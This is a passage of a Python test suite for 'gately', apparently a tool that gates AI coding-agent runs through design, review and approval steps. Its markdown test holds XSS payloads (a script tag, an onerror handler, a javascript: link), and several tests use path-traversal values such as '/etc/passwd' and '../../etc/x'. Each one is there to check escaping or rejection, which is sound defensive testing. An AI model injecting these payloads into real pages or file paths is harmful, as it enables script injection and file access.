        self.assertEqual("/usr/bin/osascript", argv[0])
        self.assertNotIn("do shell script", argv[2])
        self.assertIn("do shell script", argv[3])


class Other(Base):
    def test_lessons_reach_the_prompt(self):
        self.engine.add_lesson("Run the regression check before review, and say which file it covers.", "General", False)
        run = self.engine.start("standard", "Fix add so two plus three is five")
        text = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("Run the regression check before review", text)

    def test_dashboard_is_static(self):
        run = self.engine.start("standard", "Fix add <b>now</b>")
        path = dashboard.write()
        page = path.read_text(encoding="utf-8")
        self.assertIn(run.id, page)
        self.assertIn("default-src 'none'", page)
        self.assertNotRegex(page, r"(src|href)=['\"]https?://")
        self.assertNotIn("<b>now", page)
        self.assertIn("&lt;b&gt;now", page)

    def test_tinkerers_section_shows_unless_new(self):
        self.assertIn("For tinkerers", dashboard.write().read_text(encoding="utf-8"))
        profile.save({"experience": "none"})
        page = dashboard.write().read_text(encoding="utf-8")
        self.assertNotIn("For tinkerers", page)
        self.assertIn("Make gately yours", page)

    def test_globs(self):
        self.assertTrue(gitscope.matches("src/a/b.py", ["src/**"]))
        self.assertTrue(gitscope.matches("src/b.py", ["src/*.py"]))
        self.assertFalse(gitscope.matches("src/a/b.py", ["src/*.py"]))
        self.assertTrue(gitscope.matches("docs/x.md", ["docs/"]))
        self.assertTrue(gitscope.matches("a/b/c.txt", ["**/c.txt"]))
        self.assertFalse(gitscope.valid_glob("../x"))
        self.assertFalse(gitscope.valid_glob("/etc/passwd"))


class FirstVisit(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        base = Path(self.tmp.name)
        patcher = mock.patch.dict(os.environ, {"GATELY_HOME": str(base / "home"), "GATELY_PROJECTS_DIR": str(base / "Projects"),
                                               "GIT_CONFIG_GLOBAL": "/dev/null"})
        patcher.start()
        self.addCleanup(patcher.stop)

    def test_answers_keep_only_known_values(self):
        profile.save({"making": "web", "experience": "rocket", "ai": "codex", "evil": "x", "first_words": "a" * 400})
        data = profile.load()
        self.assertEqual("web", data["making"])
        self.assertEqual("codex", data["ai"])
        self.assertNotIn("experience", data)
        self.assertNotIn("evil", data)
        self.assertEqual(300, len(data["first_words"]))

    def test_beginner_only_when_they_said_so(self):
        self.assertFalse(profile.beginner())
        profile.save({"experience": "none"})
        self.assertTrue(profile.beginner())
        profile.save({"experience": "fair"})
        self.assertFalse(profile.beginner())

    def test_detect_ai(self):
        apps = Path(self.tmp.name) / "Applications"
        apps.mkdir()
        find = lambda name: "/x/claude" if name == "claude" else None  # noqa: E731
        self.assertEqual(["claude"], profile.detect_ai(find, apps))
        (apps / "Codex.app").mkdir()
        self.assertEqual(["claude", "codex"], profile.detect_ai(find, apps))

    def test_make_project_is_a_fresh_git_repo(self):
        p = welcome.make_project("My Tip App!")
        self.assertEqual("my-tip-app", p.name)
        self.assertEqual(welcome.projects_dir(), p.parent)
        self.assertTrue((p / ".git").is_dir())
        log = subprocess.run(["git", "log", "--oneline"], cwd=p, capture_output=True, text=True).stdout
        self.assertEqual(1, len(log.splitlines()))
        with self.assertRaisesRegex(GatelyError, "already has files"):
            welcome.make_project("my tip app")

    def test_make_project_stays_in_the_projects_folder(self):
        self.assertEqual(welcome.projects_dir(), welcome.make_project("../../etc/x").parent)
        for bad in ("   ", "...", "\U0001F600"):
            with self.assertRaises(GatelyError):
                welcome.make_project(bad)

    def test_feedback_is_kept_locally(self):
        welcome.save_feedback({"confusing": "the window", "again": "yes", "x": 1})
        saved = json.loads((Path(os.environ["GATELY_HOME"]) / "feedback.json").read_text(encoding="utf-8"))
        self.assertEqual({"confusing", "again", "at"}, set(saved[0]))

    def test_resume_screen_for_stopped_and_aborted_practice(self):
        done = {"making": "tool", "experience": "fair", "ai": "codex", "first": "fix"}
        self.assertEqual("practice", welcome.resume_screen({"profile": done, "practice": {"state": "stopped"}}))
        self.assertEqual("value", welcome.resume_screen({"profile": done, "practice": {"state": "aborted"}}))

    def test_the_page_says_so_when_it_loses_gately(self):
        page = welcome.page()
        self.assertIn("This page lost its link to gately", page)
        self.assertIn("gately got stuck", page, "a stopped practice run is explained")

    def test_resume_screen(self):
        self.assertEqual("hello", welcome.resume_screen({"profile": {}, "practice": {"state": "not started"}}))
        done = {"making": "tool", "experience": "fair", "ai": "codex", "first": "fix"}
        self.assertEqual("value", welcome.resume_screen({"profile": done, "practice": {"state": "not started"}}))
        self.assertEqual("practice", welcome.resume_screen({"profile": done, "practice": {"state": "waiting"}}))
        self.assertEqual("done", welcome.resume_screen({"profile": done, "practice": {"state": "delivered"}}))

    def test_guides_are_short_plain_and_rendered_safely(self):
        from gately.workflows import DATA
        html = guides.page()
        for slug, title in guides.GUIDES:
            text = (DATA / "guides" / f"{slug}.md").read_text(encoding="utf-8")
            self.assertIn(title, html)
            self.assertLess(len(text.split()), 400, slug)
            self.assertNotIn("!", text, slug)
            self.assertNotIn("\u2014", text, slug)
        self.assertNotIn("<script", html.split("</head>", 1)[1])
        self.assertTrue(guides.write().is_file())

    def test_skill_says_how_to_update(self):
        self.assertIn("update gately", (ROOT / "gately" / "data" / "skill" / "SKILL.md").read_text(encoding="utf-8"))

    def test_state_has_what_the_page_needs(self):
        data = welcome.state()
        for key in ("profile", "detected", "practice", "release", "version", "projects_dir", "resume"):
            self.assertIn(key, data)

    def test_hidden_buttons_stay_hidden(self):
        # A class rule like .go{display:inline-flex} beats the browser's [hidden]{display:none}, so a hidden
        # Send button showed and did nothing. Each page needs a .cls[hidden] rule for such classes.
        import re
        for page in sorted((ROOT / "gately" / "data").rglob("*.html")):
            html = page.read_text(encoding="utf-8")
            css = " ".join(re.findall(r"<style>(.*?)</style>", html, re.S))
            rules = [(sel.strip(), body) for sel, body in re.findall(r"([^{}]+)\{([^}]*)\}", css)]
            shown = {sel for sel, body in rules if re.search(r"display:\s*(?!none)", body) and "[hidden]" not in sel}
            hides = {s.strip() for sel, body in rules if re.search(r"display:\s*none", body) for s in sel.split(",")}
            for tag in re.findall(r"<[a-z]+\b[^>]*\shidden\b[^>]*>", html):
                found = re.search(r'class="([^"]*)"', tag)
                for cls in found.group(1).split() if found else []:
                    if any(f".{cls}" in [p.strip() for p in sel.split(",")] for sel in shown):
                        self.assertIn(f".{cls}[hidden]", hides, f"{page.name}: {tag[:60]}")

    def test_each_app_screen_names_its_typeface_once(self):
        # The typeface may change: each page names it in --font-ui (the system mono in --font-mono), and every rule
        # uses those variables, so one line changes it.
        import re
        from gately import live
        styles = {"welcome": welcome.page(), "taste": welcome.taste_page(), "live": live.page(), "guides": guides.page()}
        styles = {name: " ".join(re.findall(r"<style>(.*?)</style>", text, re.S)) for name, text in styles.items()}
        styles.update(review=review.PAGE_CSS, panel=review.PANEL_CSS)
        for name, css in styles.items():
            self.assertEqual(1, css.count("--font-ui:"), name)
            css = re.sub(r"@font-face\{[^}]*\}|--font-(?:ui|mono):[^;}]*", "", css)
            self.assertEqual([], re.findall(r"font(?:-family)?:[^;}]*(?:gately-ui|sans-serif|monospace|Menlo)", css), name)
            # every font-family names a variable, so a new face cannot slip in (restyle review)
            self.assertEqual([], [v for v in re.findall(r"font-family:\s*([^;}]*)", css) if not v.startswith("var(--font-")], name)
            self.assertEqual([], new_faces(css), name)
        self.assertEqual(["15px Inter", "Inter"], new_faces("a{font:15px Inter}b{font:inherit;font-family:Inter}"),
                         "the guard sees the font shorthand (re-review N10)")


class Markdown(unittest.TestCase):
    def test_everything_is_escaped_and_nothing_is_passed_through(self):
        out = markdown.render('<script>alert(1)</script>\n\n<img src=x onerror="alert(1)">\n\n'
                              "**<b>bold</b>** and `<i>code</i>` and &lt;already&gt;\n\n[click](javascript:alert(1))\n\n"
                              "```html\n<iframe src='x'></iframe>\n```")
        for raw in ("<script", "<img", "<b>", "<i>", "<iframe", "<a ", "href", "onerror=\""):
            self.assertNotIn(raw, out)
        self.assertIn("&lt;script&gt;", out)
        self.assertIn("<strong>&lt;b&gt;bold&lt;/b&gt;</strong>", out)
        self.assertIn("<code>&lt;i&gt;code&lt;/i&gt;</code>", out)
        self.assertIn("&amp;lt;already&amp;gt;", out, "entities are shown as typed, not decoded")
        self.assertIn("<pre><code>&lt;iframe src=&#x27;x&#x27;&gt;&lt;/iframe&gt;</code></pre>", out)

    def test_headings_paragraphs_bold_code(self):
        out = markdown.render("# Design\n\n## Approach\n\nEach finding gets\nthe **smallest** fix in `Timer.svelte`.")
        self.assertIn("<h3>Design</h3><h4>Approach</h4>", out)
        self.assertIn("<p>Each finding gets\nthe <strong>smallest</strong> fix in <code>Timer.svelte</code>.</p>", out)
        self.assertEqual("<h1>Top</h1>", markdown.render("# Top", shift=0))

    def test_nested_and_ordered_lists(self):
        out = markdown.render("- **Timer label (AC1).** `Timer.svelte` gets a region\n  - It shows the verdict\n"
                              "  - The focus stays\n    on Carry on\n- Help button\n\n3. third\n4. fourth\n")
        self.assertIn("<ul><li><strong>Timer label (AC1).</strong> <code>Timer.svelte</code> gets a region"
                      "<ul><li>It shows the verdict</li><li>The focus stays\non Carry on</li></ul></li>"
                      "<li>Help button</li></ul>", out)
        self.assertIn('<ol start="3"><li>third</li><li>fourth</li></ol>', out)

    def test_globs_and_snake_case_stay_as_typed(self):
        out = markdown.render("Edit src/*.ts and lib/*.js, and gately/__init__.py, not *this*.")
        self.assertIn("src/*.ts and lib/*.js, and gately/__init__.py, not <em>this</em>.", out)

    def test_tables_quotes_rules_and_links(self):
        out = markdown.render("| Check | Result |\n|---|---|\n| `types` | pass |\n\n> quoted **line**\n\n---\n\n"
                              "See [the docs](https://example.com/x).")
        self.assertIn("<thead><tr><th>Check</th><th>Result</th></tr></thead>", out)
        self.assertIn("<td><code>types</code></td><td>pass</td>", out)
        self.assertIn("<blockquote><p>quoted <strong>line</strong></p></blockquote><hr>", out)
        self.assertIn("See the docs (https://example.com/x).", out)

    def test_short_title_cuts_at_a_word_or_clause(self):
        goal = ("Close the small findings left by the last review of the reading list (run `finish-2ab3`, delivered as "
                "commit `4d5e6f7`), so the changelog's claims are true and the walkthrough is sturdy.\n\n- A timer label")
        self.assertEqual("Close the small findings left by the last review of the reading list", review.short_title(goal, ""))
        request = ("Follow-ups from the reading list's last review (branch sam/reading-list, after commit "
                   "4d5e6f7): the timer must say out loud when a session ends")
        self.assertEqual("Follow-ups from the reading list's last review", review.short_title("", request))
        self.assertEqual("Fix add so two plus three is five", review.short_title("", "Fix add so two plus three is five."))
        timer = ("A student opens one page, presses Start (or the space bar) and gets a 25-minute focus period followed "
                 "by a 5-minute break, repeating.")
        self.assertEqual("Study timer page", review.short_title(timer, "Study timer page"), "a short request is the title")
        self.assertEqual("A student opens one page, presses Start and gets a 25-minute focus…",
                         review.short_title(timer, "x " * 60), "a clause break too early is not used")
        long_words = "Make " + "everything " * 20 + "better"
        title = review.short_title("", long_words)
        self.assertTrue(title.endswith("everything…"), title)
        self.assertLessEqual(len(title), 91)


PNG = b"\x89PNG\r\n\x1a\n" + b"\0" * 400
LOOK = "\n".join(f"## {s}\n\nTest look {s.lower()} with enough words to be real." for s in identity.SECTIONS)
DIRECTION_PAGE = ("<!doctype html><html><head><style>body{font-family:Georgia,serif;background:#F5EFE6}"
                  "h1{font-size:64px}</style></head><body><h1>25:00</h1><p>A calm editorial timer with a slow "
                  "breathing circle and oversized numerals.</p><button>Start</button></body></html>")


class DesignLint(unittest.TestCase):
    def scan(self, name, text):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / name).write_text(text, encoding="utf-8")
            return [(f["level"], f["rule"]) for f in designlint.scan(tmp, [name])]

    def test_errors(self):
        self.assertIn(("error", "monospace font"), self.scan("a.css", "code{font-family:Menlo, monospace}"))
        self.assertIn(("error", "monospace font"), self.scan("V.swift", 'Text("x").font(.system(size: 12, design: .monospaced))'))
        self.assertIn(("error", "em dash"), self.scan("a.html", "<p>Fast \u2014 and calm</p>"))
        self.assertIn(("error", "exclamation mark"), self.scan("a.js", "const t = 'Great job!'"))
        self.assertIn(("error", "emoji"), self.scan("a.html", "<button>\U0001F680 Go</button>"))
        self.assertIn(("error", "hype word"), self.scan("a.html", "<h1>A seamless way to study</h1>"))
        self.assertIn(("error", "powered by AI"), self.scan("a.html", "<small>Powered by Claude</small>"))

    def test_no_false_alarms(self):
        self.assertEqual([], self.scan("a.js", "if (a !== b && !done) { x = 'ok' }"))
        self.assertEqual([], self.scan("a.css", "p{color:red !important;font-family:Georgia,serif}"))
        self.assertEqual([], self.scan("V.swift", 'Text("12").monospacedDigit()'))
        self.assertEqual([], self.scan("a.md", "![logo](x.png) Plain text."))

    def test_unbundled_web_fonts_fail(self):
        self.assertIn(("error", "font not bundled"), self.scan("a.css", "body{font-family:Poppins,'Segoe UI',sans-serif}"))
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "fonts.css").write_text("@font-face{font-family:'Poppins';src:url(poppins.woff2)}", encoding="utf-8")
            (Path(tmp) / "a.css").write_text("body{font:600 15px/1.5 Poppins, -apple-system, sans-serif}", encoding="utf-8")
            self.assertEqual([], designlint.scan(tmp, ["a.css"]))
        self.assertEqual([], self.scan("b.css", "h1{font-family:Georgia,'Times New Roman',serif}"))

    def test_ai_look_is_a_warning(self):
        found = self.scan("a.css", "h1{background:linear-gradient(90deg,#7c3aed,#2563eb);-webkit-background-clip:text}")
        self.assertIn(("warning", "AI look"), found)
        self.assertFalse(any(level == "error" for level, _ in found))


class UIWorkflow(Base):
    def setUp(self):
        super().setUp()
        self.downloads = Path(self.tmp.name) / "Downloads"
        self.downloads.mkdir()
        patcher = mock.patch("gately.notes.downloads", return_value=self.downloads)
        patcher.start()
        self.addCleanup(patcher.stop)
        (self.repo / "page.html").write_text("<!doctype html><html><body><h1>Timer</h1></body></html>", encoding="utf-8")
        self.git("add", "-A")
        self.git("commit", "-qm", "page")
        identity.save(self.engine.project, LOOK, "setup")

    def design(self, run, choices=None):
        sections = ["Options considered", "References", "Chosen direction", "Design choices", "Screens and states",
                    "Files to change", "Risks", "Rollback", "How it will be checked", "Before"]
        self.fill(run, "design", report(sections, {
            "Design choices": choices or "- Font: Poppins body, Archivo headings\n- Colour: navy with one blue accent\n- Layout: one centred card",
            "Before": "New screen, nothing before."}))
        (run.artifacts / "mockup.html").write_text("<!doctype html><html><head><title>m</title></head><body>"
                                                  "<style>body{font-family:Poppins,sans-serif;background:#0B1322;color:#EEF2FA}main{max-width:420px;margin:80px auto}</style>"
                                                  "<main><h1>Study timer</h1><p>25 minutes of focus, then a short break.</p><button>Start</button></main></body></html>", encoding="utf-8")
        self.plan(run, checks=[{"id": "app", "argv": [sys.executable, "-B", "check_app.py"], "required": True,
                                "criteria": ["AC1"]},
                               {"id": "design", "builtin": "design-lint", "required": True, "criteria": ["AC1"]}],
                  allowed=("app.py", "page.html"))

    def start_ui(self):
        run = self.engine.start("ui", "Make the timer page")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                             {"Acceptance criteria": "- AC1: the page shows a calm timer"}))
        self.engine.submit(run.id)
        return run

    def test_design_step_needs_mockup_choices_and_design_check(self):
        run = self.start_ui()
        sections = ["Options considered", "References", "Chosen direction", "Design choices", "Screens and states",
                    "Files to change", "Risks", "Rollback", "How it will be checked", "Before"]
        self.fill(run, "design", report(sections, {"Design choices": "- Font: Poppins"}))
        self.plan(run)
        with self.assertRaises(GatelyError) as caught:
            self.engine.submit(run.id)
        self.assertIn("write mockup.html", str(caught.exception))
        self.assertIn("at least three design choices", str(caught.exception))
        self.design(run)
        self.plan(run, allowed=("app.py", "page.html"))
        with self.assertRaisesRegex(GatelyError, "must include gately's design-lint check"):
            self.engine.submit(run.id)
        kinds = [json.loads(line)["kind"] for line in (run.dir / "catches.jsonl").read_text(encoding="utf-8").splitlines()]
        self.assertIn("unfinished", kinds)

    def test_full_ui_run_with_notes_and_taste(self):
        taste.add("dislike", "purple gradient backgrounds")
        run = self.start_ui()
        self.design(run, "- Font: Poppins body\n- Effect: purple gradient backgrounds behind the card\n- Layout: one centred card")
        self.engine.submit(run.id)
        saved = {"gately_notes": 1, "run": run.id, "step": "approve", "notes": [
            {"type": "dislike", "text": "too much empty space above the timer", "fx": 0.5, "fy": 0.1, "selector": "main > h1", "element_text": "Study timer"},
            {"type": "change", "text": "make Start the only big button", "fx": 0.5, "fy": 0.4, "element_text": "Start"}]}
        self.person.answers = [("sendback", "drop the gradient")]
        state = self.run_state(run)
        stamp = state["steps"]["approve"]["started_ts"] + 1
        (self.downloads / f"gately-notes-{run.id}-approve.json").write_text(json.dumps(saved), encoding="utf-8")
        os.utime(self.downloads / f"gately-notes-{run.id}-approve.json", (stamp, stamp))
        _, outcome = self.engine.approve(run.id)
        title, shown = self.person.seen[-1]
        self.assertIn("1 clash with your dislikes", shown)
        self.assertIn("press Send back or Approve at the bottom", shown)
        self.assertNotIn(str(run.artifacts), shown, "the dialog shows no file paths")
        self.assertLess(len(shown.splitlines()), 14, "the dialog stays short")
        page = (run.artifacts / "review-approve.html").read_text(encoding="utf-8")
        self.assertIn("Design choices", page)
        self.assertIn("Clashes with your dislike", page)
        self.assertIn("Approve and continue", page)
        self.assertIn("Option and click", page)
        # note cards share the card class; picking a direction must only touch section cards
        self.assertNotIn("querySelectorAll('.card')", page)
        self.assertIn("frame:n.frame", page)
        # a mockup with its own keyboard shortcuts: the guard runs before them, and the panel is marked
        mock_page = Path(self.tmp.name) / "keys.html"
        mock_page.write_text("<!doctype html><html><head><script>document.addEventListener('keydown',function(){})</script>"
                             "</head><body><button>Start</button></body></html>", encoding="utf-8")
        built = review.build_mockup(run, "approve", mock_page, self.engine._page_items(run, self.engine._step(run),
                                    self.engine._gate_summary(run, self.engine._step(run)))).read_text(encoding="utf-8")
        self.assertLess(built.index("data-gately-panel')"), built.index("document.addEventListener('keydown'"),
                        "the key guard runs before the design's own scripts")
        self.assertIn("host.setAttribute('data-gately-panel'", built)
        self.assertIn("default-src 'none'", page)
        self.assertIn("gately-review-", page)
        self.assertIn("2 note(s) read", outcome)
        self.assertIn("too much empty space above the timer", taste.path().read_text(encoding="utf-8"))
        brief = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("make Start the only big button", brief)
        self.assertIn("No monospace font where people read", brief)
        self.assertIn("This project's look", brief)
        self.design(run)
        self.engine.submit(run.id)
        _, outcome = self.engine.approve(run.id)
        self.assertNotIn("note(s) read", outcome, "the same notes file must not be read twice")
        self.assertEqual(2, len(json.loads((run.dir / "notes.json").read_text(encoding="utf-8"))))
        self.assertEqual([], notes.open_notes(self.engine.status(run.id)))
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        (self.repo / "page.html").write_text("<!doctype html><html><body><h1>Timer \u2014 focus now!</h1></body></html>", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        shots = run.artifacts / "screenshots"
        shots.mkdir(exist_ok=True)
        (shots / "after-desktop.png").write_bytes(PNG)
        (shots / "after-phone.png").write_bytes(PNG)
        self.fill(run, "review", report(["Scope reviewed", "Screenshots", "Design checklist", "States checked", "Tests read", "Findings", "Verdict"], {
            "Screenshots": "- desktop: screenshots/after-desktop.png\n- phone: screenshots/after-phone.png",
            "Findings": "- none", "Verdict": "pass"}))
        self.engine.submit(run.id)
        _, results, outcome = self.engine.run_checks(run.id)
        lint = next(r for r in results if r["id"] == "design")
        self.assertEqual("fail", lint["status"])
        self.assertTrue(any("em dash" in line for line in lint["tail"]))
        self.assertIn("sent back", outcome)
        (self.repo / "page.html").write_text("<!doctype html><html><body><h1>Timer. Focus now.</h1></body></html>", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"], {"Left out or unsure": "Fixed the copy."}))
        self.engine.submit(run.id)
        (shots / "after-desktop.png").write_bytes(PNG + b"1")
        (shots / "after-phone.png").write_bytes(PNG + b"2")
        self.fill(run, "review", report(["Scope reviewed", "Screenshots", "Design checklist", "States checked", "Tests read", "Findings", "Verdict"], {
            "Screenshots": "- desktop: screenshots/after-desktop.png\n- phone: screenshots/after-phone.png",
            "Findings": "- none", "Verdict": "pass, the copy is plain now"}))
        self.engine.submit(run.id)
        _, results, _ = self.engine.run_checks(run.id)
        self.assertTrue(all(r["status"] == "pass" for r in results))
        self.engine.approve(run.id)
        look = (run.artifacts / "review-look.html").read_text(encoding="utf-8")
        self.assertIn("alt='After: desktop'", look, "the final look shows what was built (QA I1)")
        self.assertIn("alt='After: phone'", look)
        self.assertNotIn("Study timer", look, "not the mockup approved before the build")
        self.fill(run, "summary", report(["Delivered", "Checks", "Limitations", "Follow-ups", "Taste learned"],
                                         {"Taste learned": "- like: one big Start button and nothing competing"}))
        _, outcome = self.engine.submit(run.id)
        self.assertEqual("delivered", outcome)
        self.assertIn("one big Start button", "\n".join(e["text"] for e in taste.proposed()))
        page = dashboard.write().read_text(encoding="utf-8")
        self.assertIn("Failing checks caught", page)

    def test_screenshots_must_be_real_and_new(self):
        run = self.start_ui()
        self.design(run)
        self.engine.submit(run.id)
        self.engine.approve(run.id)
        (self.repo / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        self.fill(run, "implement", report(["What changed", "How I checked it", "Left out or unsure"]))
        self.engine.submit(run.id)
        (run.artifacts / "screenshots").mkdir(exist_ok=True)
        (run.artifacts / "screenshots" / "fake.png").write_text("not an image at all, just text pretending" * 10, encoding="utf-8")
        self.fill(run, "review", report(["Scope reviewed", "Screenshots", "Design checklist", "States checked", "Tests read", "Findings", "Verdict"], {
            "Screenshots": "- desktop: screenshots/fake.png\n- phone: ../../../etc.png", "Findings": "- none", "Verdict": "pass"}))
        with self.assertRaises(GatelyError) as caught:
            self.engine.submit(run.id)
        self.assertIn("is not a PNG or JPEG", str(caught.exception))
        self.assertIn("must be inside", str(caught.exception))


class ArtDirection(Base):
    def setUp(self):
        super().setUp()
        self.downloads = Path(self.tmp.name) / "Downloads"
        self.downloads.mkdir()
        patcher = mock.patch("gately.notes.downloads", return_value=self.downloads)
        patcher.start()
        self.addCleanup(patcher.stop)

    def directions(self, run):
        sections = ["Project and audience", "References", "Direction A", "Direction B", "Direction C",
                    "How they differ", "Recommendation"]
        self.fill(run, "direction", report(sections, {
            "Direction A": "Paper: warm off-white, Georgia numerals, a slow breathing circle. " + WORDS,
            "Direction B": "Signal: black and safety orange, condensed type, a split-flap countdown. " + WORDS,
            "Direction C": "Tide: deep teal gradient field that fills as time passes, rounded type. " + WORDS}))
        (run.artifacts / "directions").mkdir(exist_ok=True)
        for letter in "abc":
            (run.artifacts / "directions" / f"{letter}.html").write_text(DIRECTION_PAGE, encoding="utf-8")

    def review_file(self, run, step, items, overall=""):
        state = self.run_state(run)
        stamp = state["steps"][step]["started_ts"] + 1
        path = self.downloads / f"gately-review-{run.id}-{step}.json"
        path.write_text(json.dumps({"gately_review": 1, "run": run.id, "step": step, "items": items, "notes": [], "overall": overall}), encoding="utf-8")
        os.utime(path, (stamp, stamp))

    def test_fork_carries_a_picked_run_on_with_another_look(self):
        run = self.engine.start("ui", "Make the timer page")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                             {"Acceptance criteria": "- AC1: the page shows a calm timer"}))
        self.engine.submit(run.id)
        self.directions(run)
        self.engine.submit(run.id)
        clone = Path(self.tmp.name) / "clone"
        with self.assertRaisesRegex(GatelyError, "picked"):
            self.engine.fork(run.id, "C", str(self.repo))
        self.engine.approve(run.id)
        self.review_file(run, "pick-look", [{"section": "direction", "index": 1, "text": "B: Signal", "decision": "pick", "note": ""}])
        self.engine.approve(run.id)
        before = (Run(self.engine.project, run.id).state_path).read_text(encoding="utf-8")
        with self.assertRaisesRegex(GatelyError, "separate clone"):
            self.engine.fork(run.id, "C", str(self.repo))
        with self.assertRaisesRegex(GatelyError, "not a git repository"):
            clone.mkdir()
            self.engine.fork(run.id, "C", str(clone))
        clone.rmdir()
        subprocess.run([*GIT, "clone", "-q", str(self.repo), str(clone)], check=True, capture_output=True)
        with self.assertRaisesRegex(GatelyError, "no direction"):
            self.engine.fork(run.id, "Z", str(clone))
        self.person.answers = [("cancel", "")]
        forked, outcome = self.engine.fork(run.id, "C", str(clone))
        self.assertIsNone(forked)
        self.assertIn("cancelled", outcome)
        self.person.answers = [("approve", "")]
        forked, outcome = self.engine.fork(run.id, "C", str(clone))
        self.assertEqual("Fork this run", self.person.seen[-1][0])
        self.assertIn("at step design", outcome)
        other = Engine(str(clone), confirmer=self.person)
        status = other.status(forked.id)
        self.assertEqual("design", status.state["workflow"]["steps"][status.state["index"]]["id"])
        self.assertTrue(status.state["look_choice"]["picked"][0].startswith("C: Tide"))
        self.assertTrue((forked.artifacts / "directions" / "c.html").is_file())
        _, problems = other.check(forked.id)
        self.assertEqual([], problems)
        brief = __import__("gately.prompts", fromlist=["build"]).build(other, status)
        self.assertIn("The owner's pick of look: C: Tide", brief)
        self.assertEqual(before, Run(self.engine.project, run.id).state_path.read_text(encoding="utf-8"), "the original run is untouched")

    def test_no_project_has_a_built_in_look(self):
        other = self.make_repo("Studyapp")
        self.assertIsNone(identity.get(Project(other)))
        self.assertEqual([], identity.taken(self.engine.project), "no look is listed until a project saves one")

    def test_new_project_gets_its_own_look(self):
        other = self.make_repo("other")
        identity.save(Project(other), LOOK.replace("Test look summary with enough words to be real.",
                                                   "Navy and gold with heavy headings."), "r1")
        run = self.engine.start("ui", "Make the timer page")
        self.fill(run, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                             {"Acceptance criteria": "- AC1: the page shows a calm timer"}))
        self.engine.submit(run.id)
        brief = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("awwwards.com", brief)
        self.assertIn("do not repeat or echo them", brief)
        self.assertIn("Navy and gold with heavy headings", brief, "another project's saved look is listed as taken")
        with self.assertRaises(GatelyError) as caught:
            self.engine.submit(run.id)
        self.directions(run)
        self.engine.submit(run.id)
        self.assertEqual("waiting", self.run_state(run)["status"])
        _, outcome = self.engine.approve(run.id)
        self.assertIn("pick a look", outcome)
        self.assertTrue((run.artifacts / "review-pick-look.html").is_file())
        page = (run.artifacts / "review-pick-look.html").read_text(encoding="utf-8")
        self.assertEqual(3, page.count("<iframe"))
        self.review_file(run, "pick-look", [{"section": "direction", "index": 1, "text": "B: Signal", "decision": "pick",
                                             "note": "but warmer, less shouty orange"}])
        _, outcome = self.engine.approve(run.id)
        self.assertIn("picked B: Signal", outcome)
        brief = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("The owner's pick of look: B: Signal", brief)
        self.assertIn("less shouty orange", brief)
        self.assertIn("identity.md", brief)
        sections = ["Options considered", "References", "Chosen direction", "Design choices", "Screens and states",
                    "Files to change", "Risks", "Rollback", "How it will be checked", "Before"]
        self.fill(run, "design", report(sections, {"Design choices": "- Font: condensed grotesk\n- Colour: black and warm amber\n- Layout: split-flap digits", "Before": "New."}))
        (run.artifacts / "mockup.html").write_text(DIRECTION_PAGE, encoding="utf-8")
        self.plan(run, checks=[{"id": "app", "argv": [sys.executable, "-B", "check_app.py"], "required": True, "criteria": ["AC1"]},
                               {"id": "design", "builtin": "design-lint", "required": True, "criteria": ["AC1"]}])
        with self.assertRaisesRegex(GatelyError, "identity.md"):
            self.engine.submit(run.id)
        (run.artifacts / "identity.md").write_text(LOOK, encoding="utf-8")
        self.engine.submit(run.id)
        self.review_file(run, "approve", [{"section": "choice", "index": 0, "text": "Font: condensed grotesk", "decision": "change",
                                           "note": "try a wider face"}])
        self.person.answers = [("approve", ""), ("sendback", "")]
        _, outcome = self.engine.approve(run.id)
        self.assertEqual("Send your changes back instead?", self.person.seen[-1][0])
        self.assertIn("sent back to design", outcome)
        self.assertIsNone(identity.get(self.engine.project), "the look is saved only when the design is approved")
        brief = __import__("gately.prompts", fromlist=["build"]).build(self.engine, self.engine.status(run.id))
        self.assertIn("try a wider face", brief)
        self.fill(run, "design", report(sections, {"Design choices": "- Font: wide grotesk\n- Colour: black and warm amber\n- Layout: split-flap digits", "Before": "New, second round."}))
        self.engine.submit(run.id)
        _, outcome = self.engine.approve(run.id)
        self.assertIn("look is saved", outcome)
        self.assertIn("Test look summary", identity.get(self.engine.project))
        second = self.engine.start("ui", "Add a settings panel to the timer")
        self.fill(second, "requirement", report(["Goal", "Scope", "Out of scope", "Acceptance criteria", "States and transitions", "Open questions"],
                                                {"Acceptance criteria": "- AC1: settings open from the timer"}))
        self.engine.submit(second.id)
        state = self.run_state(second)
        self.assertEqual("design", state["workflow"]["steps"][state["index"]]["id"])
        self.assertEqual("skipped", state["steps"]["direction"]["status"])
        self.assertEqual("skipped", state["steps"]["pick-look"]["status"])

    def test_a_look_can_allow_monospace(self):
        self.assertTrue(identity.allows_monospace("## Type\n\nIBM Plex Mono for numbers, on purpose.\n\n## Colour\n"))
        self.assertFalse(identity.allows_monospace("## Type\n\nPoppins. No monospace.\n"))
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "a.css").write_text("p{font-family:'IBM Plex Mono',monospace}", encoding="utf-8")
            self.assertEqual("warning", designlint.scan(tmp, ["a.css"], allow_mono=True)[0]["level"])


class BrowserDecision(Base):
    def setUp(self):
        super().setUp()
        self.decision = None
        self.seen_pages = []

        def browser(run, step, page):
            self.seen_pages.append(page)
            return self.decision
        self.engine = Engine(self.repo, confirmer=self.person, browser=browser)


    def test_send_back_from_the_page_is_confirmed_then_done(self):
        run = self.at_gate()
